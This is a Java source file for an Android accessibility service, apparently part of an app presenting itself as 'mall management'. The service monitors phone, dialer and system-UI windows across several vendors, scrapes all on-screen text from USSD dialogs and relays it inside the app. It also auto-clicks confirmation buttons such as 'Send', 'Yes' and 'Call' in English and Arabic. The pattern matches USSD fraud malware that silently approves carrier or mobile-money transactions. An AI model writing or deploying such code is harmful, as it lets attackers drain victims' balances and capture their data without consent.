package com.mall.management;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import java.util.List;

public class USSDAccessibilityService extends AccessibilityService {

    private static final String[] CONFIRM_BUTTONS = {
        "Send", "OK", "SEND", "Ok", "Yes", "Call",
        "إرسال", "موافق", "نعم", "اتصال", "تأكيد", "تم"
    };

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        int type = event.getEventType();
        if (type != AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
            && type != AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
            return;
        }

        CharSequence className = event.getClassName();
        CharSequence packageName = event.getPackageName();
        if (packageName == null) return;

        String pkg = packageName.toString();
        boolean ussdWindow = pkg.contains("phone") || pkg.contains("telecom")
            || pkg.contains("dialer") || pkg.contains("systemui")
            || pkg.contains("incallui") || pkg.contains("miui") || pkg.contains("xiaomi")
            || (className != null && className.toString().contains("AlertDialog"));

        if (!ussdWindow) return;

        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return;

        // Extract text and broadcast
        StringBuilder sb = new StringBuilder();
        extractText(root, sb);
        String text = sb.toString().trim();
        if (text.length() > 0) {
            android.content.Intent intent = new android.content.Intent("com.mall.management.USSD_RESPONSE");
            intent.setPackage(getPackageName());
            intent.putExtra("response", text);
            sendBroadcast(intent);
        }

        clickConfirmButtons(root);
        root.recycle();
    }

    private void extractText(AccessibilityNodeInfo node, StringBuilder sb) {
        if (node == null) return;
        if (node.getText() != null) {
            sb.append(node.getText()).append("\n");
        }
        for (int i = 0; i < node.getChildCount(); i++) {
            extractText(node.getChild(i), sb);
        }
    }

    private void clickConfirmButtons(AccessibilityNodeInfo root) {
        for (String text : CONFIRM_BUTTONS) {
            List<AccessibilityNodeInfo> buttons = root.findAccessibilityNodeInfosByText(text);
            for (AccessibilityNodeInfo button : buttons) {
                if (button.isClickable()) {
                    button.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                } else {
                    AccessibilityNodeInfo parent = button.getParent();
                    if (parent != null && parent.isClickable()) {
                        parent.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                        parent.recycle();
                    }
                }
                button.recycle();
            }
        }
    }

    @Override
    public void onInterrupt() {}

    @Override
    protected void onServiceConnected() {
        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED
            | AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.flags = AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS
            | AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS;
        info.packageNames = new String[] {
            "com.android.phone",
            "com.android.server.telecom",
            "com.android.incallui",
            "com.google.android.dialer",
            "com.coloros.phone",
            "com.oplus.dialer",
            "com.realme.dialer",
            "com.samsung.android.dialer",
            "com.miui.phone",
            "com.miui.dialer",
            "com.xiaomi.phone"
        };
        setServiceInfo(info);
    }
}
